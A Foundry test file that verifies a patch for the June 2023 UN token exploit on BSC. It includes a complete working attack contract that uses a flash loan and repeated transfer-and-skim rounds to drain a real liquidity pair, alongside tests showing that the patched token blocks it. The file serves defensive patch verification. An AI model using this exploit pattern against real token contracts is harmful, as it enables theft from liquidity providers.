// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the UN token (BSC, June 2023) transfer-to-pair + skim() drain.
//
// The fix (patch/fix.diff): UN._swapBurn(), which runs on every transfer INTO swapPair,
// no longer burns (amount * 40) / 100 UN out of the pair's own balance before calling
// sync(). It still forwards the fee UN held by the token contract and syncs. The patched
// runtime in patch/runtime/<address>.hex is the patched source (patch/src/UN.sol) compiled
// with the on-chain contract's exact compiler settings; it is built by crypto-training's
// scripts/build-poc-patch.mjs and is the same code the EVM Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2023-06-UN_exp --match-path test/UN_patch.sol -vv

interface IERC20Like {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
}

interface IPairLike {
    function swap(uint256 amount0Out, uint256 amount1Out, address to, bytes calldata data) external;
    function skim(address to) external;
    function getReserves() external view returns (uint112 reserve0, uint112 reserve1, uint32 blockTimestampLast);
}

interface IDPPOracleLike {
    function flashLoan(uint256 baseAmount, uint256 quoteAmount, address assetTo, bytes calldata data) external;
}

IDPPOracleLike constant DPP_ORACLE = IDPPOracleLike(0xFeAFe253802b77456B4627F8c2306a9CeBb5d681);
IERC20Like constant BUSD = IERC20Like(0x55d398326f99059fF775485246999027B3197955);
IERC20Like constant UN = IERC20Like(0x1aFA48B74bA7aC0C3C5A2c8B7E24eB71D440846F);
IPairLike constant PAIR = IPairLike(0x5F739a4AdE4341D4AEe049E679095BcCbe904Ee1);

/// The DeFiHackLabs attack from test/UN_exp.sol (testExploit + DPPFlashLoanCall), moved into
/// its own contract so it can run against both versions. Same calls, same constants.
contract UNAttacker {
    function run() external {
        DPP_ORACLE.flashLoan(0, 29_100 * 1e18, address(this), new bytes(1));
    }

    function DPPFlashLoanCall(address, uint256, uint256, bytes calldata) external {
        (uint256 UNReserve, uint256 USDReserve,) = PAIR.getReserves();
        uint256 amountIn = BUSD.balanceOf(address(this));
        uint256 amountOut = (9970 * amountIn * UNReserve) / (10_000 * USDReserve + 9970 * amountIn);
        BUSD.transfer(address(PAIR), amountIn);
        PAIR.swap(amountOut, 0, address(this), new bytes(0));

        UN.transfer(address(PAIR), UN.balanceOf(address(this)) * 93 / 100);
        PAIR.skim(address(this));
        UN.transfer(address(PAIR), UN.balanceOf(address(this)) * 90 / 100);
        PAIR.skim(address(this));
        UN.transfer(address(PAIR), UN.balanceOf(address(this)) * 80 / 100);
        PAIR.skim(address(this));

        (UNReserve, USDReserve,) = PAIR.getReserves();
        amountIn = UN.balanceOf(address(this));
        amountOut = (9970 * amountIn * USDReserve) / (10_000 * UNReserve + 9970 * amountIn);
        UN.transfer(address(PAIR), amountIn);
        PAIR.swap(0, amountOut, address(this), new bytes(0));

        BUSD.transfer(address(DPP_ORACLE), 29_100 * 1e18);
    }
}

/// Variant used only to show the patched loop has no profitable version: identical to
/// UNAttacker except that it buys with exactly the borrowed 29,100 BUSD and prices the final
/// sell on the UN the pair actually received (balance - reserve after the transfer).
contract UNFeeAwareAttacker {
    function run() external {
        DPP_ORACLE.flashLoan(0, 29_100 * 1e18, address(this), new bytes(1));
    }

    function DPPFlashLoanCall(address, uint256, uint256, bytes calldata) external {
        (uint256 UNReserve, uint256 USDReserve,) = PAIR.getReserves();
        uint256 amountIn = 29_100 * 1e18;
        uint256 amountOut = (9970 * amountIn * UNReserve) / (10_000 * USDReserve + 9970 * amountIn);
        BUSD.transfer(address(PAIR), amountIn);
        PAIR.swap(amountOut, 0, address(this), new bytes(0));

        UN.transfer(address(PAIR), UN.balanceOf(address(this)) * 93 / 100);
        PAIR.skim(address(this));
        UN.transfer(address(PAIR), UN.balanceOf(address(this)) * 90 / 100);
        PAIR.skim(address(this));
        UN.transfer(address(PAIR), UN.balanceOf(address(this)) * 80 / 100);
        PAIR.skim(address(this));

        UN.transfer(address(PAIR), UN.balanceOf(address(this)));
        (UNReserve, USDReserve,) = PAIR.getReserves();
        amountIn = UN.balanceOf(address(PAIR)) - UNReserve;
        amountOut = (9970 * amountIn * USDReserve) / (10_000 * UNReserve + 9970 * amountIn);
        PAIR.swap(0, amountOut, address(this), new bytes(0));

        BUSD.transfer(address(DPP_ORACLE), 29_100 * 1e18);
    }
}

contract UNPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x1afa48b74ba7ac0c3c5a2c8b7e24eb71d440846f.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 28_864_173);
        vm.label(address(DPP_ORACLE), "DPPOracle");
        vm.label(address(BUSD), "BUSD");
        vm.label(address(UN), "UN");
        vm.label(address(PAIR), "Pair");
    }

    function _applyPatch() internal {
        vm.etch(address(UN), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _reserves() internal view returns (uint256 un, uint256 busd) {
        (uint112 r0, uint112 r1,) = PAIR.getReserves();
        return (r0, r1);
    }

    /// Control: on the original UN the attack drains the pair's BUSD.
    function test_vulnerable_exploitDrainsPair() public {
        (, uint256 busdBefore) = _reserves();
        UNAttacker attacker = new UNAttacker();
        attacker.run();
        (uint256 unAfter, uint256 busdAfter) = _reserves();
        emit log_named_decimal_uint("vulnerable: attacker BUSD profit", BUSD.balanceOf(address(attacker)), 18);
        emit log_named_decimal_uint("vulnerable: pair BUSD reserve before", busdBefore, 18);
        emit log_named_decimal_uint("vulnerable: pair BUSD reserve after", busdAfter, 18);
        emit log_named_decimal_uint("vulnerable: pair UN reserve after", unAfter, 18);
        assertGt(BUSD.balanceOf(address(attacker)), 13_000 ether, "vulnerable pair should be drained");
        assertLt(busdAfter, busdBefore - 13_000 ether, "pair lost BUSD");
    }

    /// The patched token: the same attack reverts and the pair keeps its reserves.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        (uint256 unBefore, uint256 busdBefore) = _reserves();
        uint256 pairBusdBefore = BUSD.balanceOf(address(PAIR));
        UNAttacker attacker = new UNAttacker();
        vm.expectRevert(bytes("Unswap: K"));
        attacker.run();
        (uint256 unAfter, uint256 busdAfter) = _reserves();
        emit log_named_decimal_uint("patched: attacker BUSD", BUSD.balanceOf(address(attacker)), 18);
        emit log_named_decimal_uint("patched: pair BUSD balance", BUSD.balanceOf(address(PAIR)), 18);
        assertEq(BUSD.balanceOf(address(attacker)), 0, "attacker gets nothing");
        assertEq(BUSD.balanceOf(address(PAIR)), pairBusdBefore, "pair keeps its BUSD");
        assertEq(unAfter, unBefore, "UN reserve unchanged");
        assertEq(busdAfter, busdBefore, "BUSD reserve unchanged");
    }

    /// The best case for the attacker on the patched token: the same buy + 3 transfer/skim
    /// rounds, but the final sell asks only for what the UN the pair really received is worth
    /// (so the K check passes), and the attacker brings its own BUSD to cover any shortfall.
    /// The round trip still loses money: without the burn there is nothing to harvest.
    function test_patched_feeAwareLoopLosesMoney() public {
        _applyPatch();
        UNFeeAwareAttacker attacker = new UNFeeAwareAttacker();
        uint256 cushion = 29_100 ether;
        deal(address(BUSD), address(attacker), cushion);
        (, uint256 busdBefore) = _reserves();
        attacker.run();
        (, uint256 busdAfter) = _reserves();
        uint256 left = BUSD.balanceOf(address(attacker));
        emit log_named_decimal_uint("patched: attacker BUSD after repaying (had 29,100 own)", left, 18);
        emit log_named_decimal_uint("patched: attacker loss", cushion - left, 18);
        assertLt(left, cushion, "the loop must lose money");
        assertGe(busdAfter, busdBefore, "pair not drained");
    }

    /// Honest trading through the pair still works on the patched token, and a sell no longer
    /// shrinks the pool's UN reserve.
    function test_patched_buyAndSellStillWork() public {
        _applyPatch();
        address alice = makeAddr("alice");
        deal(address(BUSD), alice, 1_000 ether);

        // Buy UN with 1,000 BUSD.
        (uint256 unR, uint256 busdR) = _reserves();
        uint256 out = (9970 * 1_000 ether * unR) / (10_000 * busdR + 9970 * 1_000 ether);
        vm.startPrank(alice);
        BUSD.transfer(address(PAIR), 1_000 ether);
        PAIR.swap(out, 0, alice, new bytes(0));
        vm.stopPrank();
        uint256 aliceUn = UN.balanceOf(alice);
        emit log_named_decimal_uint("buy: alice UN received (93% after buy fee)", aliceUn, 18);
        assertEq(aliceUn, out - (out / 100) * 7, "buyer gets the swap output minus the 7% fee");

        // Sell it back: transfer in, then swap the amount the pair actually received.
        (unR, busdR) = _reserves();
        vm.prank(alice);
        UN.transfer(address(PAIR), aliceUn);
        (uint256 unSynced,) = _reserves();
        assertGe(unSynced, unR, "the transfer no longer burns the pool's UN");
        uint256 received = UN.balanceOf(address(PAIR)) - unSynced;
        uint256 busdOut = (9970 * received * busdR) / (10_000 * unSynced + 9970 * received);
        vm.prank(alice);
        PAIR.swap(0, busdOut, alice, new bytes(0));
        emit log_named_decimal_uint("sell: UN credited to the pair", received, 18);
        emit log_named_decimal_uint("sell: alice BUSD back", BUSD.balanceOf(alice), 18);
        assertGt(BUSD.balanceOf(alice), 0, "sell pays out");
        assertLt(BUSD.balanceOf(alice), 1_000 ether, "round trip costs fees");
        (uint256 unEnd,) = _reserves();
        assertEq(unEnd, unSynced + received, "UN reserve booked the sold UN");
    }
}
